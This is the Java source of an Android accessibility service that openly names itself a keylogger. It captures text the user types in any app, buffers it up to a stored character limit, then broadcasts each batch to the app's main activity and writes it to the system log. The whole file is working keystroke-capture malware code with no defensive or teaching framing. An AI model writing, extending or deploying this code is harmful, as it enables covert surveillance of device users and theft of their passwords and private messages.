package com.example.keylogger;

import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.AccessibilityServiceInfo;
import android.content.Intent;
import android.content.SharedPreferences;
import android.text.TextUtils;
import android.util.Log;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;

import androidx.localbroadcastmanager.content.LocalBroadcastManager;

import java.util.List;

public class MyAccessibilityService extends AccessibilityService {
    private static final String TAG = "KeyloggerService";
    private String lastCapturedText = "";
    private StringBuilder capturedText = new StringBuilder();
    private int characterLimit = 10;  // Default character limit
    private int characterCount = 0;   // To track the number of captured characters

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (event.getEventType() == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
            AccessibilityNodeInfo nodeInfo = getRootInActiveWindow();

            if (nodeInfo != null) {
                // Get the current text change from the event
                List<CharSequence> eventTextList = event.getText();

                if (eventTextList != null && !eventTextList.isEmpty()) {
                    // Join all CharSequences in the list into a single string
                    String newText = TextUtils.join("", eventTextList);

                    if (!newText.isEmpty() || !newText.equals(lastCapturedText)) {
                        String newCharacters = "";

                        if (newText.length() > lastCapturedText.length()) {
                            // Capture added text, including spaces and symbols
                            newCharacters = newText.substring(lastCapturedText.length());
                        } else if (newText.length() < lastCapturedText.length()) {
                            // Handle backspace - don't count as characters
                            lastCapturedText = newText;
                            return;
                        }

                        // Add new characters to captured text
                        if (!newCharacters.isEmpty()) {
                            capturedText.append(newCharacters);
                            characterCount += newCharacters.length();

                            // Check if we have reached the character limit
                            if (characterCount >= characterLimit) {
                                // Send the captured text to MainActivity via broadcast
                                Intent intent = new Intent("KEY_CAPTURED");
                                intent.putExtra("key", capturedText.toString());
                                LocalBroadcastManager.getInstance(this).sendBroadcast(intent);

                                Log.d(TAG, "Captured text: " + capturedText.toString());

                                // Reset the buffer and character count
                                capturedText.setLength(0); // Clear the buffer
                                characterCount = 0;
                            }
                        }

                        lastCapturedText = newText;
                    }
                }
            }
        }
    }

    @Override
    public void onInterrupt() {
        Log.d(TAG, "Accessibility Service Interrupted");
    }

    @Override
    protected void onServiceConnected() {
        super.onServiceConnected();

        // Read the characterLimit from SharedPreferences
        SharedPreferences sharedPreferences = getSharedPreferences("KeyloggerPrefs", MODE_PRIVATE);
        characterLimit = sharedPreferences.getInt("characterLimit", 10); // Default to 10 if not set

        AccessibilityServiceInfo info = new AccessibilityServiceInfo();
        info.eventTypes = AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED;
        info.feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC;
        info.notificationTimeout = 100;
        setServiceInfo(info);

        Log.d(TAG, "Service connected. Character limit: " + characterLimit);
    }
}
